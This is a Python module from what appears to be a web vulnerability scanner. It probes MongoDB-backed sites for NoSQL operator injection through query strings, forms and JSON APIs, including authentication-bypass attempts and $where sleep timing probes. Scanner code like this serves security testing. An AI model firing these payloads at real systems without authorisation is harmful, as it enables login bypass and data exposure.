"""NoSQL injection probes (MongoDB-style operator injection).

MongoDB/Express back-ends evaluate *query operators* such as ``$ne`` or
``$regex`` that reach the query engine when the application builds a query
from user input.  Unlike SQL injection no quoting or syntax is needed - the
operator travels in the parameter *name* (or JSON body), so SQL-flavoured
payloads never fire.

Three techniques are implemented:

* **operator injection** - ``param[$ne]``, ``param[$gt]``, ``param[$lt]``,
  ``param[$exists]``, ``param[$regex]``; a Mongo/JS error signature in the
  response confirms it, otherwise a clear result-set differential is reported
  as ``possible``.
* **authentication bypass** - the baseline is rejected (401/403 or an
  "invalid credentials" body) while an operator payload is accepted (200/302,
  possibly with a fresh session cookie).
* **time-based blind** - ``$where=sleep(5000)`` measured twice, skipped when
  the baseline answers slowly.

JSON APIs are handled as well: for endpoints answering ``application/json``
the scanner harvests candidate field names from the payload (object keys and
"field is required" style error messages) and submits operator bodies.

All findings are plain dicts (``type``, ``url``, ``param``, ``severity``,
``confidence``, ``evidence``) so they flow into the CLI, GUI and reporting
layer like every other web finding.
"""

from __future__ import annotations

import json
import re
from typing import Any
from urllib.parse import parse_qsl, quote, urlencode, urlparse, urlunparse

import requests

from .crawler import DEFAULT_TIMEOUT, SESSION

#: Operators injected as parameter names, with the value sent alongside.
OPERATOR_PAYLOADS: tuple[tuple[str, str], ...] = (
    ("$ne", "sxnonexistent0000"),
    ("$gt", ""),
    ("$lt", "zzzzzzzzzz"),
    ("$exists", "true"),
    ("$regex", "^a"),
)

#: MongoDB / driver / server-side JavaScript error signatures.
NOSQL_SIGNATURES: tuple[str, ...] = (
    r"mongoservererror",
    r"mongoerror",
    r"mongodb\.driver",
    r"bsonerror",
    r"operationfailure",
    r"e11000",
    r"duplicate key error",
    r"cannot use \$where",
    r"unknown operator",
    r"invalid \$",
    r"must contain a field named",
    r"documents? failed to parse",
    r"jsonparseerror",
    r"unable to parse",
)

#: Markers that identify a rejected request in a baseline body.
AUTH_FAILURE_MARKERS: tuple[str, ...] = (
    "invalid credentials",
    "unauthorized",
    "unauthorised",
    "authentication failed",
    "login failed",
    "incorrect password",
    "wrong password",
    "access denied",
    "forbidden",
)

#: Value used with ``$ne`` - should not exist in any real dataset.
NE_SENTINEL = "sxnonexistent0000"

#: A result-set difference must exceed both the absolute and the relative
#: threshold to count as a differential.
DIFF_MIN_BYTES = 200
DIFF_RATIO = 0.2

#: Seconds the ``$where`` payload sleeps and the measured-delay threshold.
WHERE_SLEEP = 5.0
WHERE_THRESHOLD = WHERE_SLEEP - 0.5

#: A baseline slower than this makes timing comparisons meaningless.
BASELINE_TIME_LIMIT = 2.0

#: Field names guessed for JSON APIs when nothing can be harvested.
GENERIC_FIELDS: tuple[str, ...] = (
    "username",
    "user",
    "email",
    "password",
    "id",
    "name",
    "q",
    "search",
    "token",
)

#: Maximum number of harvested/guessed fields probed per JSON endpoint.
MAX_JSON_FIELDS = 8


# -- helpers -------------------------------------------------------------------


def _finding(
    ftype: str,
    url: str,
    severity: str,
    confidence: str,
    evidence: str,
    param: str = "",
) -> dict[str, Any]:
    """Build a normalised finding dict (same shape as ``vuln_scan``)."""
    return {
        "type": ftype,
        "url": url,
        "param": param,
        "severity": severity,
        "confidence": confidence,
        "evidence": evidence[:300],
    }


def _elapsed(response: requests.Response) -> float | None:
    """Client-measured request duration, or ``None`` when unavailable."""
    elapsed = getattr(response, "elapsed", None)
    if elapsed is None:
        return None
    try:
        return float(elapsed.total_seconds())
    except Exception:  # noqa: BLE001 - test doubles without a timedelta
        return None


def _match_signature(body: str) -> str | None:
    """Return the first MongoDB/JS error signature present in *body*."""
    body = body.lower()
    for signature in NOSQL_SIGNATURES:
        if re.search(signature, body):
            return signature
    return None


def _with_named_param(url: str, name: str, value: str) -> str:
    """Return *url* with query parameter *name* set to *value* (replacing it)."""
    parsed = urlparse(url)
    pairs = [
        (k, v)
        for k, v in parse_qsl(parsed.query, keep_blank_values=True)
        if k != name
    ]
    pairs.append((name, value))
    return urlunparse(parsed._replace(query=urlencode(pairs, quote_via=quote)))


def _with_extra_param(url: str, name: str, value: str) -> str:
    """Return *url* with an *additional* query parameter."""
    parsed = urlparse(url)
    pairs = list(parse_qsl(parsed.query, keep_blank_values=True))
    pairs.append((name, value))
    return urlunparse(parsed._replace(query=urlencode(pairs, quote_via=quote)))


def _is_auth_failure(response: requests.Response) -> bool:
    """True when the response looks like a rejected request."""
    if response.status_code in (401, 403):
        return True
    body = (response.text or "")[:2000].lower()
    return any(marker in body for marker in AUTH_FAILURE_MARKERS)


def _is_auth_success(response: requests.Response) -> bool:
    """True when the response looks like an accepted request."""
    if response.status_code in (200, 201, 204, 301, 302, 303, 307, 308):
        return True
    return bool(getattr(response, "cookies", None)) and bool(response.cookies)


def _size_delta(baseline_len: int, response_len: int) -> int:
    """Absolute size difference between the baseline and a probe response."""
    return abs(response_len - baseline_len)


def _analyse(
    baseline: requests.Response,
    response: requests.Response,
    param: str,
    operator: str,
    url: str,
) -> dict[str, Any] | None:
    """Compare a probe response with the baseline and return a finding."""
    baseline_text = baseline.text or ""
    body = response.text or ""

    # 1) the server evaluated the operator and complained about it
    signature = _match_signature(body)
    if signature and not _match_signature(baseline_text):
        return _finding(
            "nosql_operator_injection",
            url,
            "critical",
            "confirmed",
            f"Mongo/JS error signature matched operator '{operator}': {signature}",
            param,
        )

    # 2) a rejected request became an accepted one -> authentication bypass
    if _is_auth_failure(baseline) and _is_auth_success(response):
        if response.status_code != baseline.status_code or body != baseline_text:
            return _finding(
                "nosql_auth_bypass",
                url,
                "critical",
                "confirmed",
                f"operator '{operator}' turned a rejected request "
                f"({baseline.status_code}) into {response.status_code} - "
                "authentication bypass",
                param,
            )

    # 3) the result set changed noticeably while the status stayed the same
    if response.status_code == baseline.status_code:
        baseline_len = len(baseline_text)
        delta = _size_delta(baseline_len, len(body))
        threshold = max(DIFF_MIN_BYTES, int(baseline_len * DIFF_RATIO))
        if delta > threshold:
            return _finding(
                "nosql_operator_injection",
                url,
                "high",
                "possible",
                f"operator '{operator}' changed the result size by {delta} bytes "
                f"(baseline {baseline_len} -> {len(body)})",
                param,
            )
    return None


def _where_finding(
    param: str, url: str, delay1: float, delay2: float
) -> dict[str, Any]:
    """Finding for a confirmed ``$where`` timing delay."""
    return _finding(
        "nosql_time_based",
        url,
        "critical",
        "confirmed",
        f"$where payload delayed {delay1:.1f}s then {delay2:.1f}s via '{param}' "
        f"(threshold {WHERE_THRESHOLD:.1f}s)",
        param,
    )


# -- query-parameter probing ---------------------------------------------------


def probe_url(
    url: str,
    param: str,
    baseline: requests.Response,
    baseline_elapsed: float | None = None,
    timeout: float = DEFAULT_TIMEOUT,
) -> list[dict[str, Any]]:
    """Probe one query parameter with NoSQL operator payloads."""
    findings: list[dict[str, Any]] = []
    for operator, value in OPERATOR_PAYLOADS:
        probe = _with_named_param(url, f"{param}[{operator}]", value)
        try:
            response = SESSION.get(probe, timeout=timeout, allow_redirects=True)
        except requests.RequestException:
            return findings
        finding = _analyse(baseline, response, param, operator, response.url)
        if finding is not None:
            findings.append(finding)
            if finding["type"] == "nosql_auth_bypass":
                return findings
    if baseline_elapsed is not None and baseline_elapsed < BASELINE_TIME_LIMIT:
        findings.extend(_probe_where_url(url, param, timeout))
    return findings


def _probe_where_url(
    url: str, param: str, timeout: float
) -> list[dict[str, Any]]:
    """Time-based blind probe using a top-level ``$where`` parameter."""
    probe = _with_extra_param(url, "$where", f"sleep({int(WHERE_SLEEP)})")
    try:
        first = SESSION.get(probe, timeout=timeout, allow_redirects=True)
    except requests.RequestException:
        return []
    delay1 = _elapsed(first)
    if delay1 is None or delay1 < WHERE_THRESHOLD:
        return []
    try:
        second = SESSION.get(probe, timeout=timeout, allow_redirects=True)
    except requests.RequestException:
        return []
    delay2 = _elapsed(second)
    if delay2 is None or delay2 < WHERE_THRESHOLD:
        return []
    return [_where_finding(param, second.url, delay1, delay2)]


# -- form probing --------------------------------------------------------------


def _submit(action: str, method: str, data: dict[str, str], timeout: float):
    """Submit *data* to a form action; ``None`` on transport failure."""
    try:
        if method == "post":
            return SESSION.post(action, data=data, timeout=timeout)
        return SESSION.get(action, params=data, timeout=timeout)
    except requests.RequestException:
        return None


def probe_form(
    form: dict[str, Any], timeout: float = DEFAULT_TIMEOUT
) -> list[dict[str, Any]]:
    """Probe every form field with NoSQL operator payloads."""
    action = form.get("action") or ""
    method = (form.get("method") or "get").lower()
    fields = [f for f in form.get("fields", []) if f.get("name")]
    if not fields:
        return []

    blank = {f["name"]: "" for f in fields}
    baseline = _submit(action, method, dict(blank), timeout)
    if baseline is None:
        return []
    baseline_elapsed = _elapsed(baseline)

    findings: list[dict[str, Any]] = []
    for field in fields:
        name = field["name"]
        for operator, value in OPERATOR_PAYLOADS:
            data = dict(blank)
            data[f"{name}[{operator}]"] = value
            response = _submit(action, method, data, timeout)
            if response is None:
                break
            finding = _analyse(baseline, response, name, operator, response.url)
            if finding is not None:
                findings.append(finding)
                if finding["type"] == "nosql_auth_bypass":
                    return findings

    if baseline_elapsed is not None and baseline_elapsed < BASELINE_TIME_LIMIT:
        data = dict(blank)
        data["$where"] = f"sleep({int(WHERE_SLEEP)})"
        first = _submit(action, method, data, timeout)
        delay1 = _elapsed(first) if first is not None else None
        if delay1 is not None and delay1 >= WHERE_THRESHOLD:
            second = _submit(action, method, data, timeout)
            delay2 = _elapsed(second) if second is not None else None
            if delay2 is not None and delay2 >= WHERE_THRESHOLD:
                findings.append(_where_finding("$where", action, delay1, delay2))
    return findings


# -- JSON API probing ----------------------------------------------------------


def _harvest_fields(text: str) -> list[str]:
    """Collect candidate field names from a JSON payload or error message."""
    fields: list[str] = []

    def add(name: str) -> None:
        if name and name not in fields and len(name) <= 40:
            fields.append(name)

    try:
        payload = json.loads(text)
    except (ValueError, TypeError):
        payload = None
    if isinstance(payload, dict):
        for key, value in payload.items():
            if isinstance(key, str):
                add(key)
            if isinstance(value, dict):
                for nested in value:
                    if isinstance(nested, str):
                        add(nested)
            elif isinstance(value, list) and value and isinstance(value[0], dict):
                for nested in value[0]:
                    if isinstance(nested, str):
                        add(nested)
    elif isinstance(payload, list) and payload and isinstance(payload[0], dict):
        for key in payload[0]:
            if isinstance(key, str):
                add(key)

    patterns = (
        r"['\"]([A-Za-z_][A-Za-z0-9_]{1,30})['\"] is required",
        r"must have (?:property|field) ['\"]([A-Za-z_][A-Za-z0-9_]{1,30})['\"]",
        r"['\"]([A-Za-z_][A-Za-z0-9_]{1,30})['\"] is not a valid",
        r"['\"]([A-Za-z_][A-Za-z0-9_]{1,30})['\"] field is required",
    )
    for pattern in patterns:
        for match in re.finditer(pattern, text):
            add(match.group(1))
    return fields


def _operator_bodies(field: str) -> list[tuple[str, dict[str, Any]]]:
    """JSON bodies carrying a NoSQL operator for *field*."""
    return [
        ("$ne", {field: {"$ne": NE_SENTINEL}}),
        ("$ne-null", {field: {"$ne": None}}),
        ("$gt", {field: {"$gt": ""}}),
        ("$exists", {field: {"$exists": True}}),
        ("$regex", {field: {"$regex": ".*"}}),
    ]


def probe_json_api(
    url: str, baseline: requests.Response, timeout: float = DEFAULT_TIMEOUT
) -> list[dict[str, Any]]:
    """Probe a JSON endpoint with operator bodies (harvested field names)."""
    content_type = ""
    if baseline.headers:
        content_type = baseline.headers.get("Content-Type", "")
    if "json" not in content_type.lower():
        return []

    fields = _harvest_fields(baseline.text or "")
    if not fields:
        fields = list(GENERIC_FIELDS)
    fields = fields[:MAX_JSON_FIELDS]

    baseline_elapsed = _elapsed(baseline)
    findings: list[dict[str, Any]] = []
    for field in fields:
        for operator, body in _operator_bodies(field):
            try:
                response = SESSION.post(
                    url,
                    json=body,
                    headers={"Content-Type": "application/json"},
                    timeout=timeout,
                    allow_redirects=True,
                )
            except requests.RequestException:
                return findings
            finding = _analyse(baseline, response, field, operator, response.url)
            if finding is not None:
                findings.append(finding)
                if finding["type"] == "nosql_auth_bypass":
                    return findings

    if baseline_elapsed is not None and baseline_elapsed < BASELINE_TIME_LIMIT:
        body = {"$where": f"sleep({int(WHERE_SLEEP)})"}
        try:
            first = SESSION.post(
                url,
                json=body,
                headers={"Content-Type": "application/json"},
                timeout=timeout,
                allow_redirects=True,
            )
            delay1 = _elapsed(first)
            if delay1 is not None and delay1 >= WHERE_THRESHOLD:
                second = SESSION.post(
                    url,
                    json=body,
                    headers={"Content-Type": "application/json"},
                    timeout=timeout,
                    allow_redirects=True,
                )
                delay2 = _elapsed(second)
                if delay2 is not None and delay2 >= WHERE_THRESHOLD:
                    findings.append(
                        _where_finding("$where", url, delay1, delay2)
                    )
        except requests.RequestException:
            pass
    return findings


__all__ = [
    "NOSQL_SIGNATURES",
    "OPERATOR_PAYLOADS",
    "probe_form",
    "probe_json_api",
    "probe_url",
]
